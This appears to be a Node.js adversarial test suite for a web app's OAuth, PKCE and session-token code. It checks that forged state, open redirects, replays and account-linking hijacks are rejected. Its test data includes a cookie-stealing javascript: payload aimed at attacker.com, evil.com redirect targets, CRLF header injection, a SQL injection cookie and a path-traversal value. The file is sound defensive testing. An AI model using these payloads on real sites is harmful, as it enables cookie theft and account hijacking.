import { register } from 'node:module';
import { describe, it, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';

// Register test loader hook to resolve Next.js imports under Node ESM
register('./auth-test-loader.mjs', import.meta.url);

import {
  getAuthSecret,
  sanitizeReturnTo,
  generateCodeVerifier,
  generateCodeChallenge,
  createSignedOAuthState,
  verifySignedOAuthState,
  generateSessionToken
} from '../src/lib/server/auth/crypto.mjs';

import {
  isSupportedProvider,
  getProviderConfig,
  getAuthorizationUrl,
  exchangeCodeForTokens,
  fetchUserProfile
} from '../src/lib/server/auth/oauth-providers.mjs';

import {
  SESSION_COOKIE_NAME,
  SESSION_COOKIE_MAX_AGE,
  getOAuthStateCookieName,
  getSessionCookieOptions,
  getOAuthStateCookieOptions,
  parseCookies,
  serializeCookie,
  getCookieFromRequest,
  setSessionCookie,
  clearSessionCookie,
  setOAuthStateCookie,
  clearOAuthStateCookie,
  getClientIp,
  getSessionFromRequest
} from '../src/lib/server/auth/session.mjs';

import {
  findOAuthAccount,
  findUserById,
  findUserByEmail,
  createOAuthUserWithAccount,
  linkOAuthAccount,
  getLinkedAccounts,
  unlinkOAuthAccount,
  createSession,
  findSession,
  deleteSession
} from '../src/lib/server/auth/db.mjs';

import {
  createSignedBlogSessionToken,
  verifySignedBlogSessionToken
} from '../src/lib/server/blog/session.mjs';

import {
  resolveBlogSessionUserFromToken
} from '../src/lib/server/blog/auth.mjs';

// Route handlers
const loginRoute = await import('../app/api/auth/[provider]/login/route.js');
const callbackRoute = await import('../app/api/auth/[provider]/callback/route.js');
const logoutRoute = await import('../app/api/auth/logout/route.js');
const meRoute = await import('../app/api/auth/me/route.js');
const unlinkRoute = await import('../app/api/auth/unlink/route.js');

/**
 * Creates a mock database pool for adversarial route tests.
 */
function createMockDbPool(handlers = []) {
  const queries = [];

  const executeHandler = async (text, values) => {
    queries.push({ text: text.trim(), values });
    const normalized = text.replace(/\s+/g, ' ').trim();

    for (const handler of handlers) {
      const match = handler.match
        ? (typeof handler.match === 'function' ? handler.match(normalized, values) : normalized.includes(handler.match))
        : true;

      if (match) {
        if (handler.error) throw handler.error;
        const rows = typeof handler.rows === 'function' ? handler.rows(values) : (handler.rows || []);
        return {
          rows,
          rowCount: handler.rowCount !== undefined ? handler.rowCount : rows.length
        };
      }
    }
    return { rows: [], rowCount: 0 };
  };

  const client = {
    queries,
    query: executeHandler,
    release: () => {}
  };

  const pool = {
    queries,
    query: executeHandler,
    connect: async () => client,
    end: async () => {}
  };

  return { pool, client, queries };
}

describe('Adversarial Security & Stress-Testing Suite: OAuth Backend & Crypto', () => {
  const originalFetch = globalThis.fetch;
  const originalEnv = { ...process.env };

  beforeEach(() => {
    process.env.AUTH_SECRET = 'test-adversarial-secret-32-chars-long-entropy-key';
    process.env.BLOG_SESSION_SECRET = 'test-blog-secret-32-chars-long-entropy-key';
    delete globalThis.__zenithBlogDatabasePool;
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
    process.env = { ...originalEnv };
    delete globalThis.__zenithBlogDatabasePool;
  });

  // =========================================================================
  // 1. Cryptographic State Forgery & Tampering
  // =========================================================================
  describe('1. Cryptographic State Forgery & Tampering', () => {
    it('rejects state token if payload bytes are bit-flipped or mutated', () => {
      const genuineState = createSignedOAuthState({
        provider: 'google',
        action: 'login',
        returnTo: '/tools'
      });

      const [payload, sig] = genuineState.split('.');

      // Mutate 1 character in payload
      const tamperedChar = payload[0] === 'e' ? 'f' : 'e';
      const tamperedPayload = tamperedChar + payload.slice(1);
      const forgedState = `${tamperedPayload}.${sig}`;

      const result = verifySignedOAuthState(forgedState);
      assert.equal(result, null, 'Bit-flipped payload must fail verification');
    });

    it('rejects state token if signature is tampered, truncated, or appended with garbage', () => {
      const genuineState = createSignedOAuthState({
        provider: 'google',
        action: 'login',
        returnTo: '/tools'
      });

      const [payload, sig] = genuineState.split('.');

      // 1. Bit-flip in signature
      const flippedSigChar = sig[sig.length - 1] === 'A' ? 'B' : 'A';
      const forgedSig = sig.slice(0, -1) + flippedSigChar;
      assert.equal(verifySignedOAuthState(`${payload}.${forgedSig}`), null);

      // 2. Truncated signature
      const truncatedSig = sig.slice(0, 20);
      assert.equal(verifySignedOAuthState(`${payload}.${truncatedSig}`), null);

      // 3. Appended garbage
      const bloatedSig = sig + 'GARBAGE123';
      assert.equal(verifySignedOAuthState(`${payload}.${bloatedSig}`), null);

      // 4. Empty signature
      assert.equal(verifySignedOAuthState(`${payload}.`), null);
      assert.equal(verifySignedOAuthState(`.${sig}`), null);
    });

    it('prevents action privilege escalation via payload tampering (login -> link)', () => {
      const genuineState = createSignedOAuthState({
        provider: 'google',
        action: 'login',
        returnTo: '/tools'
      });

      const [payloadB64, sig] = genuineState.split('.');
      const decoded = JSON.parse(Buffer.from(payloadB64, 'base64url').toString('utf8'));

      // Attacker attempts to change action from login to link
      decoded.action = 'link';
      decoded.userId = 'victim-user-id-12345';
      const forgedPayloadB64 = Buffer.from(JSON.stringify(decoded)).toString('base64url');
      const forgedState = `${forgedPayloadB64}.${sig}`;

      const result = verifySignedOAuthState(forgedState);
      assert.equal(result, null, 'Tampered action must fail signature verification');
    });

    it('prevents returnTo redirection hijacking via payload tampering', () => {
      const genuineState = createSignedOAuthState({
        provider: 'google',
        action: 'login',
        returnTo: '/tools'
      });

      const [payloadB64, sig] = genuineState.split('.');
      const decoded = JSON.parse(Buffer.from(payloadB64, 'base64url').toString('utf8'));

      // Attack vectors
      const attackVectors = [
        'https://attacker-controlled.site/steal',
        'http://phishing.example.com',
        '//evil.com/redirect',
        '/\\evil.com/bypass',
        'javascript:fetch("https://attacker.com?c="+document.cookie)',
        'data:text/html,<script>evil()</script>',
        '/tools\r\nSet-Cookie: pwned=1\r\n'
      ];

      for (const attackTarget of attackVectors) {
        decoded.returnTo = attackTarget;
        const forgedPayloadB64 = Buffer.from(JSON.stringify(decoded)).toString('base64url');
        const forgedState = `${forgedPayloadB64}.${sig}`;

        const verified = verifySignedOAuthState(forgedState);
        assert.equal(verified, null, `Signature verification must reject forged returnTo: ${attackTarget}`);
      }
    });

    it('sanitizes malicious returnTo inputs even if passed to state generator', () => {
      const attackVectors = [
        'https://evil.com',
        '//evil.com',
        '/\\evil.com',
        'javascript:alert(1)',
        'data:text/html,bad',
        '/tools\r\nSet-Cookie: bad=1'
      ];

      for (const vector of attackVectors) {
        const state = createSignedOAuthState({
          provider: 'google',
          action: 'login',
          returnTo: vector
        });

        const verified = verifySignedOAuthState(state);
        assert.ok(verified, 'Genuine token with sanitized path should verify');
        assert.equal(verified.returnTo, '/', `Attack vector "${vector}" must sanitize to "/"`);
      }
    });

    it('rejects cross-provider state injection attacks', () => {
      // Attacker generates signed state for discord
      const discordState = createSignedOAuthState({
        provider: 'discord',
        action: 'login',
        returnTo: '/tools'
      });

      // Attacker attempts to use it on google endpoint
      const result = verifySignedOAuthState(discordState, { expectedProvider: 'google' });
      assert.equal(result, null, 'State token with mismatched expectedProvider must return null');
    });

    it('rejects malformed and non-standard state string formats', () => {
      const invalidTokens = [
        '',
        '   ',
        'no-dots-in-this-token',
        'one.two.three.four',
        'null',
        'undefined',
        '.',
        '..',
        'a.',
        '.b',
        'invalid_base64url%^&*$.signature',
        JSON.stringify({ provider: 'google' }),
        null,
        undefined,
        12345,
        {},
        []
      ];

      for (const token of invalidTokens) {
        const result = verifySignedOAuthState(token);
        assert.equal(result, null, `Invalid state format should return null: ${String(token)}`);
      }
    });

    it('rejects state tokens at and beyond expiration boundaries', () => {
      const now = Math.floor(Date.now() / 1000);

      // Create state expiring in 60 seconds
      const state = createSignedOAuthState(
        { provider: 'google', action: 'login', ttlSeconds: 60 },
        process.env.AUTH_SECRET
      );

      // 1. Valid at current time
      const validCheck = verifySignedOAuthState(state, { currentTime: now + 30 });
      assert.ok(validCheck, 'Token within TTL must verify');

      // 2. Boundary: exact expiration timestamp (exp == currentTime)
      const exactExpCheck = verifySignedOAuthState(state, { currentTime: now + 60 });
      assert.equal(exactExpCheck, null, 'Token must be rejected at exact expiration time (exp <= now)');

      // 3. Past expiration: exp + 1 second
      const pastExpCheck = verifySignedOAuthState(state, { currentTime: now + 61 });
      assert.equal(pastExpCheck, null, 'Token must be rejected 1 second past expiration');

      // 4. Corrupted non-numeric exp in forged payload
      const [payloadB64, sig] = state.split('.');
      const decoded = JSON.parse(Buffer.from(payloadB64, 'base64url').toString('utf8'));
      decoded.exp = 'never';
      const forgedB64 = Buffer.from(JSON.stringify(decoded)).toString('base64url');
      assert.equal(verifySignedOAuthState(`${forgedB64}.${sig}`), null);
    });

    it('enforces constant-time comparison without throwing on length mismatches', () => {
      const state = createSignedOAuthState({ provider: 'google' });
      const [payload, sig] = state.split('.');

      // Short signature
      assert.doesNotThrow(() => {
        const res = verifySignedOAuthState(`${payload}.short`);
        assert.equal(res, null);
      });

      // Long signature
      assert.doesNotThrow(() => {
        const res = verifySignedOAuthState(`${payload}.${sig}${sig}`);
        assert.equal(res, null);
      });

      // Valid length but completely different bytes
      const randomWrongSig = crypto.randomBytes(Buffer.from(sig).length).toString('base64url');
      assert.doesNotThrow(() => {
        const res = verifySignedOAuthState(`${payload}.${randomWrongSig}`);
        assert.equal(res, null);
      });
    });
  });

  // =========================================================================
  // 2. PKCE S256 Verifier & Challenge Mismatch
  // =========================================================================
  describe('2. PKCE S256 Verifier & Challenge Mismatch', () => {
    it('verifies that mismatched verifiers fail SHA-256 S256 challenge validation', () => {
      const verifierA = generateCodeVerifier();
      const verifierB = generateCodeVerifier();

      assert.notEqual(verifierA, verifierB);

      const challengeA = generateCodeChallenge(verifierA);
      const challengeB = generateCodeChallenge(verifierB);

      assert.notEqual(challengeA, challengeB);

      // Verify computing SHA256 of verifierB does not match challengeA
      const hashB = crypto.createHash('sha256').update(verifierB).digest('base64url');
      assert.notEqual(hashB, challengeA, 'Verifier B hash must not match Challenge A');
    });

    it('rejects empty, null, or non-string PKCE verifiers defensively', () => {
      assert.throws(() => generateCodeChallenge(''), /PKCE verifier must be a non-empty string/);
      assert.throws(() => generateCodeChallenge(null), /PKCE verifier must be a non-empty string/);
      assert.throws(() => generateCodeChallenge(undefined), /PKCE verifier must be a non-empty string/);
      assert.throws(() => generateCodeChallenge(12345), /PKCE verifier must be a non-empty string/);
    });

    it('generates high entropy PKCE verifiers meeting RFC 7636 requirements', () => {
      const verifiers = new Set();
      for (let i = 0; i < 100; i++) {
        const v = generateCodeVerifier();
        assert.ok(v.length >= 43, 'Verifier length must be >= 43 characters per RFC 7636');
        assert.ok(v.length <= 128, 'Verifier length must be <= 128 characters per RFC 7636');
        assert.match(v, /^[a-zA-Z0-9_-]+$/, 'Verifier must only use unreserved URL-safe characters');
        verifiers.add(v);
      }
      assert.equal(verifiers.size, 100, 'All 100 verifiers must be distinct');
    });

    it('ensures token exchange includes code_verifier for PKCE-supported providers and omits for Facebook', async () => {
      const recordedBodies = [];
      globalThis.fetch = async (url, options) => {
        recordedBodies.push({ url, body: options.body });
        return {
          ok: true,
          json: async () => ({ access_token: 'mock-token', token_type: 'Bearer' })
        };
      };

      // 1. Google (supportsPkce: true)
      await exchangeCodeForTokens('google', 'auth_code_123', {
        codeVerifier: 'google-test-verifier-abc'
      });
      assert.ok(recordedBodies[0].body.includes('code_verifier=google-test-verifier-abc'));

      // 2. Facebook (supportsPkce: false)
      await exchangeCodeForTokens('facebook', 'fb_auth_code_456', {
        codeVerifier: 'should-be-omitted'
      });
      assert.equal(recordedBodies[1].body.includes('code_verifier='), false);
    });
  });

  // =========================================================================
  // 3. Session Forgery, Tampering & Revocation
  // =========================================================================
  describe('3. Session Forgery, Tampering & Revocation', () => {
    it('generates session tokens with 256 bits of entropy and collision resistance', () => {
      const tokens = new Set();
      for (let i = 0; i < 1000; i++) {
        const token = generateSessionToken();
        assert.ok(token.length >= 43, '32 bytes base64url must be >= 43 chars');
        assert.match(token, /^[a-zA-Z0-9_-]+$/);
        tokens.add(token);
      }
      assert.equal(tokens.size, 1000, 'Zero collisions across 1,000 session tokens');
    });

    it('rejects empty, blank, or malicious cookie strings in getSessionFromRequest', async () => {
      const { pool } = createMockDbPool([
        {
          match: 'WHERE s.session_token = $1 AND s.expires_at > NOW()',
          rows: []
        }
      ]);
      globalThis.__zenithBlogDatabasePool = pool;

      const maliciousCookieHeaders = [
        'zenith_session=',
        'zenith_session=   ',
        'zenith_session="null"',
        'zenith_session=\' OR 1=1 --',
        'zenith_session=../../etc/passwd',
        'other_cookie=123'
      ];

      for (const header of maliciousCookieHeaders) {
        const req = new Request('http://localhost:3000/api/auth/me', {
          headers: { cookie: header }
        });
        const session = await getSessionFromRequest(req);
        assert.equal(session, null, `Should return null for header: ${header}`);
      }
    });

    it('rejects expired sessions in database query contract', async () => {
      // Mock DB: sessions query has WHERE s.expires_at > NOW()
      const { pool } = createMockDbPool([
        {
          match: 'WHERE s.session_token = $1 AND s.expires_at > NOW()',
          rows: [] // Expired row filtered by PostgreSQL
        }
      ]);
      globalThis.__zenithBlogDatabasePool = pool;

      const session = await findSession('expired-session-token');
      assert.equal(session, null, 'Expired session must return null');
    });

    it('rejects sessions belonging to deactivated users (is_active = false)', async () => {
      const { pool } = createMockDbPool([
        {
          match: 'WHERE s.session_token = $1 AND s.expires_at > NOW()',
          rows: [{
            session_id: 'sess-1',
            session_user_id: 'user-deactivated',
            session_token: 'active-token',
            expires_at: new Date(Date.now() + 60000),
            user_id: 'user-deactivated',
            name: 'Deactivated User',
            email: 'deactivated@zenith.gg',
            role: 'user',
            is_active: false,
            session_version: 1
          }]
        }
      ]);
      globalThis.__zenithBlogDatabasePool = pool;

      const session = await findSession('active-token');
      assert.equal(session, null, 'Deactivated user session must return null');
    });

    it('revokes session immediately upon logout and clears cookie with Max-Age=0', async () => {
      let deletedToken = null;
      const { pool } = createMockDbPool([
        {
          match: 'DELETE FROM sessions WHERE session_token = $1',
          rows: (vals) => {
            deletedToken = vals[0];
            return [{ id: 'sess-1' }];
          },
          rowCount: 1
        }
      ]);
      globalThis.__zenithBlogDatabasePool = pool;

      const validToken = generateSessionToken();
      const req = new Request('http://localhost:3000/api/auth/logout', {
        method: 'POST',
        headers: {
          cookie: `zenith_session=${validToken}`,
          accept: 'application/json'
        }
      });

      const res = await logoutRoute.POST(req);
      assert.equal(res.status, 200);
      assert.equal(deletedToken, validToken, 'Session token must be deleted from DB');

      // Set-Cookie header must clear the cookie
      const setCookie = res.headers.get('set-cookie') || '';
      assert.ok(setCookie.includes('zenith_session=;'));
      assert.ok(setCookie.includes('Max-Age=0'));
    });

    it('rejects tampered, forged, or expired Blog Admin signed session tokens', async () => {
      const user = {
        userId: 'admin-1',
        role: 'admin',
        sessionVersion: 1
      };

      const genuineToken = await createSignedBlogSessionToken(user, {
        BLOG_SESSION_SECRET: process.env.BLOG_SESSION_SECRET
      });

      const [payloadB64, sig] = genuineToken.split('.');

      // 1. Bit-flip in payload
      const tamperedPayload = (payloadB64[0] === 'a' ? 'b' : 'a') + payloadB64.slice(1);
      const res1 = await verifySignedBlogSessionToken(`${tamperedPayload}.${sig}`, {
        BLOG_SESSION_SECRET: process.env.BLOG_SESSION_SECRET
      });
      assert.equal(res1, null, 'Blog admin session must reject tampered payload');

      // 2. Tampered signature
      const res2 = await verifySignedBlogSessionToken(`${payloadB64}.wrongsignature`, {
        BLOG_SESSION_SECRET: process.env.BLOG_SESSION_SECRET
      });
      assert.equal(res2, null, 'Blog admin session must reject invalid HMAC signature');

      // 3. Expired token (simulate past exp)
      const decoded = JSON.parse(Buffer.from(payloadB64, 'base64url').toString('utf8'));
      decoded.exp = Math.floor(Date.now() / 1000) - 30; // 30s ago
      const expiredPayloadB64 = Buffer.from(JSON.stringify(decoded)).toString('base64url');

      // Even if signed with secret
      const cryptoRuntime = globalThis.crypto;
      const key = await cryptoRuntime.subtle.importKey(
        'raw',
        new TextEncoder().encode(process.env.BLOG_SESSION_SECRET),
        { name: 'HMAC', hash: 'SHA-256' },
        false,
        ['sign']
      );
      const sigBuf = await cryptoRuntime.subtle.sign('HMAC', key, new TextEncoder().encode(expiredPayloadB64));
      const expiredSig = Buffer.from(sigBuf).toString('base64url');

      const res3 = await verifySignedBlogSessionToken(`${expiredPayloadB64}.${expiredSig}`, {
        BLOG_SESSION_SECRET: process.env.BLOG_SESSION_SECRET
      });
      assert.equal(res3, null, 'Expired blog admin session must return null');
    });

    it('invalidates blog admin sessions on session_version mismatch (revocation simulation)', async () => {
      const genuineToken = await createSignedBlogSessionToken(
        { userId: 'admin-1', role: 'admin', sessionVersion: 1 },
        { BLOG_SESSION_SECRET: process.env.BLOG_SESSION_SECRET }
      );

      // User session_version in database was incremented to 2 (e.g. password change / logout all)
      const { pool } = createMockDbPool([
        {
          match: 'FROM users WHERE id = $1',
          rows: [{
            id: 'admin-1',
            name: 'Admin User',
            email: 'admin@zenith.gg',
            role: 'admin',
            is_active: true,
            session_version: 2 // DB has version 2, token has ver 1!
          }]
        }
      ]);
      globalThis.__zenithBlogDatabasePool = pool;

      process.env.BLOG_AUTH_ENABLED = 'true';
      const resolved = await resolveBlogSessionUserFromToken(genuineToken);
      assert.equal(resolved, null, 'Session version mismatch must invalidate the token');
    });
  });

  // =========================================================================
  // 4. Route Handlers Adversarial Probing & Error Handling
  // =========================================================================
  describe('4. Route Handlers Adversarial Probing & Error Handling', () => {
    it('prevents state replay attacks: state cookie is cleared upon callback consumption', async () => {
      const stateToken = createSignedOAuthState({
        provider: 'google',
        action: 'login',
        returnTo: '/tools'
      });

      globalThis.fetch = async () => ({
        ok: true,
        json: async () => ({ access_token: 'tok' })
      });

      const { pool } = createMockDbPool([
        {
          match: 'FROM oauth_accounts WHERE provider = $1',
          rows: [{ id: 'acc-1', user_id: 'uid-1', provider: 'google', provider_user_id: 'guid-1' }]
        },
        {
          match: 'FROM users WHERE id = $1',
          rows: [{ id: 'uid-1', name: 'User 1', email: 'u1@zenith.gg', role: 'user', is_active: true }]
        },
        {
          match: 'INSERT INTO sessions',
          rows: [{ id: 'sess-1', user_id: 'uid-1', session_token: 'new-tok', expires_at: new Date() }]
        }
      ]);
      globalThis.__zenithBlogDatabasePool = pool;

      const req = new Request(`http://localhost:3000/api/auth/google/callback?code=mock_code&state=${encodeURIComponent(stateToken)}`, {
        headers: {
          cookie: `zenith_oauth_state_google=${stateToken}`
        }
      });

      const res = await callbackRoute.GET(req, { params: { provider: 'google' } });
      assert.equal(res.status, 302);

      // Verify the state cookie is cleared in response headers
      const setCookies = res.headers.getSetCookie ? res.headers.getSetCookie() : [res.headers.get('set-cookie')];
      const stateCleared = setCookies.some((header) =>
        header.includes('zenith_oauth_state_google=') && header.includes('Max-Age=0')
      );
      assert.ok(stateCleared, 'OAuth state cookie must be cleared on callback consumption to prevent replay');

      // Now simulate replaying the same callback request WITHOUT state cookie (as browser cleared it)
      const replayReq = new Request(`http://localhost:3000/api/auth/google/callback?code=mock_code&state=${encodeURIComponent(stateToken)}`);
      const replayRes = await callbackRoute.GET(replayReq, { params: { provider: 'google' } });
      assert.equal(replayRes.status, 302);
      const replayLocation = new URL(replayRes.headers.get('location'), 'http://localhost:3000');
      assert.equal(replayLocation.searchParams.get('auth_error'), 'invalid_state', 'Replay without cookie must fail');
    });

    it('rejects callback with state token from another provider even if signatures are valid', async () => {
      // Token signed for Discord
      const discordState = createSignedOAuthState({
        provider: 'discord',
        action: 'login',
        returnTo: '/tools'
      });

      // Sent to Google callback with Google state cookie name
      const req = new Request(`http://localhost:3000/api/auth/google/callback?code=mock_code&state=${encodeURIComponent(discordState)}`, {
        headers: {
          cookie: `zenith_oauth_state_google=${discordState}`
        }
      });

      const res = await callbackRoute.GET(req, { params: { provider: 'google' } });
      assert.equal(res.status, 302);
      const targetUrl = new URL(res.headers.get('location'), 'http://localhost:3000');
      assert.equal(targetUrl.searchParams.get('auth_error'), 'invalid_state', 'Cross-provider state must be rejected');
    });

    it('prevents account linking hijacking if external provider is already linked to another user', async () => {
      const stateToken = createSignedOAuthState({
        provider: 'google',
        action: 'link',
        userId: 'current-user-id',
        returnTo: '/profile'
      });

      globalThis.fetch = async (url) => {
        if (String(url).includes('token')) {
          return { ok: true, json: async () => ({ access_token: 'google_token' }) };
        }
        return {
          ok: true,
          json: async () => ({
            sub: 'claimed_google_id_888',
            email: 'attacker@evil.com',
            email_verified: true,
            name: 'Attacker'
          })
        };
      };

      const { pool } = createMockDbPool([
        // Mock current session for current-user-id
        {
          match: 'WHERE s.session_token = $1 AND s.expires_at > NOW()',
          rows: [{
            session_id: 's-1',
            session_user_id: 'current-user-id',
            session_token: 'curr-sess',
            expires_at: new Date(Date.now() + 60000),
            user_id: 'current-user-id',
            name: 'Current User',
            email: 'current@zenith.gg',
            role: 'user',
            is_active: true
          }]
        },
        // Account is already linked to a DIFFERENT victim user ('victim-user-id')
        {
          match: 'FROM oauth_accounts WHERE provider = $1 AND provider_user_id = $2',
          rows: [{
            id: 'acc-existing',
            user_id: 'victim-user-id',
            provider: 'google',
            provider_user_id: 'claimed_google_id_888'
          }]
        }
      ]);
      globalThis.__zenithBlogDatabasePool = pool;

      const req = new Request(`http://localhost:3000/api/auth/google/callback?code=good_code&state=${encodeURIComponent(stateToken)}`, {
        headers: {
          cookie: `zenith_oauth_state_google=${stateToken}; zenith_session=curr-sess`
        }
      });

      const res = await callbackRoute.GET(req, { params: { provider: 'google' } });
      assert.equal(res.status, 302);
      const targetUrl = new URL(res.headers.get('location'), 'http://localhost:3000');
      assert.equal(targetUrl.searchParams.get('auth_error'), 'provider_already_linked');
    });

    it('enforces emailVerified check: never auto-links an unverified email to existing account', async () => {
      const stateToken = createSignedOAuthState({
        provider: 'discord',
        action: 'login',
        returnTo: '/tools'
      });

      globalThis.fetch = async (url) => {
        if (String(url).includes('token')) {
          return { ok: true, json: async () => ({ access_token: 'discord_token' }) };
        }
        return {
          ok: true,
          json: async () => ({
            id: 'unverified_discord_id',
            email: 'victim@zenith.gg',
            verified: false, // UNVERIFIED email!
            username: 'Scammer'
          })
        };
      };

      let newAccountCreated = false;
      let findUserByEmailCalled = false;

      const { pool } = createMockDbPool([
        // 1. findOAuthAccount -> null
        {
          match: 'FROM oauth_accounts WHERE provider = $1 AND provider_user_id = $2',
          rows: []
        },
        // 2. findUserByEmail -> should NOT be called because emailVerified is false
        {
          match: 'FROM users WHERE LOWER(email) = LOWER($1)',
          rows: () => {
            findUserByEmailCalled = true;
            return [{
              id: 'victim-user-id',
              email: 'victim@zenith.gg',
              role: 'user',
              is_active: true
            }];
          }
        },
        // createOAuthUserWithAccount queries:
        {
          match: 'INSERT INTO users',
          rows: () => {
            newAccountCreated = true;
            return [{ id: 'new-user-id', name: 'Scammer', email: 'victim@zenith.gg', role: 'user', is_active: true }];
          }
        },
        {
          match: 'INSERT INTO oauth_accounts',
          rows: [{ id: 'acc-new', user_id: 'new-user-id', provider: 'discord', provider_user_id: 'unverified_discord_id' }]
        },
        {
          match: 'INSERT INTO sessions',
          rows: [{ id: 'sess-new', user_id: 'new-user-id', session_token: 'token-xyz', expires_at: new Date() }]
        }
      ]);
      globalThis.__zenithBlogDatabasePool = pool;

      const req = new Request(`http://localhost:3000/api/auth/discord/callback?code=discord_code&state=${encodeURIComponent(stateToken)}`, {
        headers: {
          cookie: `zenith_oauth_state_discord=${stateToken}`
        }
      });

      const res = await callbackRoute.GET(req, { params: { provider: 'discord' } });
      assert.equal(res.status, 302);

      // CRITICAL SECURITY ASSERTION: Must NOT look up or link to victim account!
      assert.equal(findUserByEmailCalled, false, 'Unverified email MUST NOT trigger user email lookup or auto-linking');
      assert.equal(newAccountCreated, true, 'Unverified identity must create new user account instead');

    });

    it('blocks unlink request when user attempts to disconnect sole provider without password', async () => {
      const { pool } = createMockDbPool([
        // Session query
        {
          match: 'WHERE s.session_token = $1 AND s.expires_at > NOW()',
          rows: [{
            session_id: 's-1',
            session_user_id: 'user-sole',
            session_token: 'valid-sess',
            expires_at: new Date(Date.now() + 60000),
            user_id: 'user-sole',
            name: 'Sole User',
            email: 'sole@zenith.gg',
            password_hash: null, // No password
            role: 'user',
            is_active: true
          }]
        },
        // Linked accounts: only 1 provider ('google')
        {
          match: 'SELECT provider, provider_user_id',
          rows: [{ provider: 'google', provider_user_id: 'guid-123' }]
        }
      ]);
      globalThis.__zenithBlogDatabasePool = pool;

      const req = new Request('http://localhost:3000/api/auth/unlink', {
        method: 'POST',
        headers: {
          cookie: 'zenith_session=valid-sess',
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({ provider: 'google' })
      });

      const res = await unlinkRoute.POST(req);
      assert.equal(res.status, 400);
      const data = await res.json();
      assert.equal(data.success, false);
      assert.equal(data.error, 'Cannot unlink sole provider');
    });

    it('rejects unauthenticated requests to POST /api/auth/unlink', async () => {
      const req = new Request('http://localhost:3000/api/auth/unlink', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ provider: 'google' })
      });

      const res = await unlinkRoute.POST(req);
      assert.equal(res.status, 401);
      const data = await res.json();
      assert.equal(data.error, 'Unauthorized');
    });

    it('sanitizes open-redirect attempts across login, callback, and logout handlers', async () => {
      // 1. Login route
      const loginReq = new Request('http://localhost:3000/api/auth/google/login?returnTo=https://evil.com/phish');
      const loginRes = await loginRoute.GET(loginReq, { params: { provider: 'google' } });
      const authUrl = new URL(loginRes.headers.get('location'));
      const verifiedState = verifySignedOAuthState(authUrl.searchParams.get('state'));
      assert.equal(verifiedState.returnTo, '/', 'Login route must sanitize returnTo to /');

      // 2. Logout route (GET)
      const logoutReq = new Request('http://localhost:3000/api/auth/logout?returnTo=//attacker.com');
      const logoutRes = await logoutRoute.GET(logoutReq);
      const logoutLoc = new URL(logoutRes.headers.get('location'), 'http://localhost:3000');
      assert.equal(logoutLoc.pathname, '/', 'Logout route must sanitize protocol-relative returnTo');
      assert.equal(logoutLoc.origin, 'http://localhost:3000');
    });
  });
});
